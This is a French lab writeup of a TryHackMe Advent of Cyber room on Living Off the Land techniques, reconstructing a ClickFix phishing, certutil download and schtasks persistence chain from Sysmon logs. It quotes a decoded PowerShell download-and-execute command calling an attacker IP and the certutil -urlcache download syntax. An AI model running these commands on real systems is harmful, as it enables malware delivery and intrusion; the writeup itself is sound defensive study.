### Writeup TryHackMe : Advent of Cyber 2026 - Jour 18 (Homemade)
- **Parcours :** Advent of Cyber 2026
- **Module :** Jour 18 - Living Off the Land (LOTL), LOLBins & Sysmon Log Analysis
- **Date :** 19/12/2026
- **Niveau :** Débutant

---

#### Objectifs de la Room
Comprendre le concept de **Living Off the Land (LOTL)** (abuser d'outils Windows légitimes et signés pour passer sous le radar des antivirus), et utiliser les logs **Sysmon** dans l'Observateur d'événements (*Event Viewer*) pour reconstituer une chaîne d'attaque complète : exécution initiale, téléchargement de payload et persistance.

#### Ce qui a été fait dans la room
- **Fondamentaux LOTL & LOLBins :**
  - Identification du projet de référence **`LOLBAS`** qui catalogue les exécutables Windows légitimes (*LOLBins*) pouvant être détournés (équivalent Linux : *GTFOBins*).
  - Compréhension du pourquoi les attaques LOTL contournent les antivirus classiques (processus signés Microsoft, noyés dans le bruit d'administration normal, moins de traces sur disque).
- **Phase 1 — Phishing (ClickFix) & Exécution (`task3-logs.evtx`) :**
  - Technique d'ingénierie sociale **ClickFix** : faux CAPTCHA qui copie silencieusement une commande PowerShell obfusquée en **Base64** dans le presse-papiers de la victime et lui demande de la coller dans `Win + R` (*Exécuter*).
  - Analyse de l'**Event ID 1** (*Process Create*) : identification du processus parent (`explorer.exe`) lançant `powershell.exe -nop -w hidden -ec <Base64>`.
  - Décodage du Base64 (en **UTF-16LE**) révélant la commande de téléchargement et d'exécution en mémoire : `IEX (New-Object Net.WebClient).DownloadString('hxxp://179[.]197[.]236[.]7/update.ps1')`.
  - Analyse de l'**Event ID 3** (*Network connection*) : confirmation de la connexion réseau sortante effectuée par le même `ProcessId` vers le serveur malveillant.
- **Phase 2 — Téléchargement du malware avec un LOLBin (`task4-logs.evtx`) :**
  - Utilisation de l'utilitaire natif **`certutil.exe`** (normalement dédié aux certificats) avec l'option **`-urlcache`** (combinée à `-split -f`) pour télécharger la charge utile secondaire (`stage2.exe`).
  - Analyse de l'**Event ID 11** (*File created*) : localisation du fichier écrit sur le disque (`C:\Windows\stage2.exe`).
- **Phase 3 — Persistance via tâche planifiée (`task5-logs.evtx`) :**
  - Analyse de l'**Event ID 1** (*Process Create*) : identification de l'utilitaire natif **`schtasks.exe`** utilisé pour créer une tâche planifiée et assurer la persistance au redémarrage.
  - Identification du contexte utilisateur d'exécution de la tâche planifiée dans la ligne de commande (`SYSTEM`).
